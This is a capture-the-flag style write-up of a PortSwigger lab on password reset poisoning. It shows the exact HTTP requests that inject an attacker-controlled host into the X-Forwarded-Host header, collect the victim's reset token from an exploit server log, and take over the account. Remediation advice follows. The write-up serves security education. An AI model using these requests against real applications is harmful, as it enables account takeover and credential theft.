# Password Reset Poisoning via Middleware

**Difficulty:** Practitioner  
**Vulnerability:** Password Reset Poisoning  
**Attack Type:** Host Header Injection / Account Takeover  
**Testing Tool:** Caido  
**Target:** PortSwigger Web Security Academy

## 1. Vulnerability Overview

Password Reset Poisoning occurs when an application uses an attacker-controlled HTTP header to construct password reset URLs.

In this lab, the application trusted the `X-Forwarded-Host` header when generating password reset links.

By supplying an attacker-controlled domain through this header, it was possible to manipulate the reset link sent to the victim.

When the victim clicked the poisoned link, their password reset token was sent to the attacker's Exploit Server, resulting in account takeover.

## 2. Source & Sink Identification

**Source — Attacker-Controlled Input**

```http
X-Forwarded-Host: attacker-domain.com
```

The application accepted the `X-Forwarded-Host` header without properly validating whether it came from a trusted proxy.

**Sink — Password Reset URL Generation**

The application used the supplied hostname when constructing the absolute password reset URL.

Conceptually, the vulnerable behavior was:

```text
https://<X-Forwarded-Host>/forgot-password?token=<reset-token>
```

This allowed an attacker to control the destination domain of the password reset link.

## 3. Vulnerable Behavior Analysis

The original password reset request was:

```http
POST /forgot-password HTTP/1.1
Host: <lab-domain>
Content-Type: application/x-www-form-urlencoded

username=wiener
```

After understanding the request structure, I modified it to target Carlos.

### Modified Request

```http
POST /forgot-password HTTP/1.1
Host: <lab-domain>
X-Forwarded-Host: <exploit-server-domain>
Content-Type: application/x-www-form-urlencoded

username=carlos
```

**Important Header Difference:**

- `Host`: Identifies the actual destination host receiving the HTTP request.
- `X-Forwarded-Host`: Commonly used by reverse proxies to communicate the original host to backend applications.

I kept the original `Host` unchanged because the request still needed to reach the PortSwigger lab server.

I injected the exploit server's hostname into `X-Forwarded-Host` because the application trusted this value when constructing the password reset URL.

I did not include `https://` because `X-Forwarded-Host` expects a hostname, not a complete URL.

## 4. Proof of Concept (PoC)

### Step 1 — Capture the Password Reset Request

I submitted a password reset request for my own account (`wiener`) and captured the following endpoint using Caido:

```http
POST /forgot-password
```

This helped identify the request structure and parameter required for password reset.

### Step 2 — Poison the Reset URL

I modified the request:

```http
X-Forwarded-Host: <exploit-server-domain>
```

And changed the request body:

```http
username=carlos
```

The server responded with:

```http
HTTP/1.1 200 OK
```

The response indicated that a password reset email had been requested.

### Step 3 — Capture the Reset Token

I opened the Exploit Server and checked its **Access Log**.

An incoming request appeared:

```http
GET /forgot-password?temp-forgot-password-token=<captured-token> HTTP/1.1
User-Agent: Mozilla/5.0 (Victim) ...
```

The victim's browser had requested the attacker-controlled domain.

The reset token was exposed in the URL's query parameter and captured in the Access Log.

**Why did the Exploit Server return 404?**

The Exploit Server did not have a `/forgot-password` endpoint. However, the incoming request had already been recorded in its Access Log.

Therefore, the 404 response did not prevent token capture.

### Step 4 — Use the Captured Token

I copied the captured token and replaced the exploit server's domain with the original lab domain.

The resulting URL followed this structure:

```text
https://<lab-domain>/forgot-password?temp-forgot-password-token=<captured-token>
```

This allowed me to access the legitimate password reset functionality using Carlos's token.

### Step 5 — Reset Carlos's Password

I submitted a new password through the password reset form.

The request contained:

```http
POST /forgot-password?temp-forgot-password-token=<captured-token>
```

With the form parameters:

```text
temp-forgot-password-token=<captured-token>
new-password-1=<new-password>
new-password-2=<new-password>
```

The server returned:

```http
HTTP/1.1 302 Found
Location: /
```

This indicated that the password reset operation had been accepted.

### Step 6 — Authenticate as Carlos

I logged in using:

```text
Username: carlos
Password: <new-password>
```

The application returned:

```http
HTTP/1.1 302 Found
Location: /my-account?id=carlos
```

A subsequent request to `/my-account?id=carlos` returned HTTP 200 and displayed Carlos's account information.

The lab was successfully solved.

## 5. Payload Breakdown

| Component | Purpose |
|---|---|
| `POST /forgot-password` | Initiates the password reset process |
| `Host: <lab-domain>` | Keeps the request directed to the legitimate lab server |
| `X-Forwarded-Host` | Attempts to control the hostname used in reset URL generation |
| `username=carlos` | Requests a reset link for the victim |
| `temp-forgot-password-token` | Identifies the password reset operation |

## 6. Attack Flow

1. Identify the password reset endpoint.
2. Capture the request using Caido.
3. Inject an attacker-controlled hostname through `X-Forwarded-Host`.
4. Request a password reset for Carlos.
5. Wait for the victim to click the poisoned reset link.
6. Capture the reset token through the Exploit Server Access Log.
7. Replace the exploit server's domain with the original application domain.
8. Use the captured token to reset Carlos's password.
9. Log in as Carlos and confirm account takeover.

## 7. Impact

Successful exploitation can result in:

- Password reset token disclosure.
- Unauthorized password changes.
- Account takeover.
- Unauthorized access to sensitive user information.
- Potential compromise of other accounts if the same reset mechanism affects multiple users.

The severity depends on the application's password reset implementation, token validity, and victim interaction requirements.

## 8. Remediation

**1. Use a Trusted Application Origin**

Generate password reset URLs using a predefined, trusted application URL rather than request-controlled headers.

**2. Validate Proxy Headers**

Only trust forwarding headers received from explicitly configured reverse proxies.

The reverse proxy should remove or overwrite untrusted client-supplied forwarding headers.

**3. Secure Password Reset Tokens**

- Generate cryptographically secure, unpredictable tokens.
- Bind each token to the intended user and reset operation.
- Make tokens single-use.
- Apply a short expiration time.
- Invalidate tokens after successful password changes.

**4. Avoid Sensitive Information Leakage**

Ensure reset tokens are never sent to attacker-controlled external domains. Use appropriate referrer policies and avoid unnecessary third-party resources on reset pages.

## 9. Key Learning Points

- `Host` and `X-Forwarded-Host` serve different purposes.
- A forwarding header is not automatically trustworthy just because it has an `X-Forwarded` prefix.
- Middleware and reverse proxy configurations can introduce security vulnerabilities.
- Password reset functionality is an important authentication attack surface.
- Password reset tokens behave like temporary bearer credentials.
- A 404 response from an attacker-controlled endpoint does not necessarily mean token capture failed.
- Always validate the impact by completing the password reset and authenticating as the affected account in an authorized test environment.

## 10. Real-World Testing Notes

During an authorized penetration test:

- Inspect password reset requests manually.
- Test `X-Forwarded-Host` and other relevant forwarding headers.
- Observe whether the generated reset URL changes.
- Use Burp Collaborator, another authorized OAST service, or a controlled HTTP endpoint to observe incoming requests.
- Check whether sensitive reset tokens are exposed in query strings.
- Validate account impact using accounts specifically provided or authorized for testing.

A dedicated domain or server is not always necessary. OAST services can help identify and observe out-of-band interactions.

**Reference:**
- [PortSwigger — Password reset poisoning via middleware](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware)
- OWASP Web Security Testing Guide — Testing for Weak Password Change or Reset Functionalities
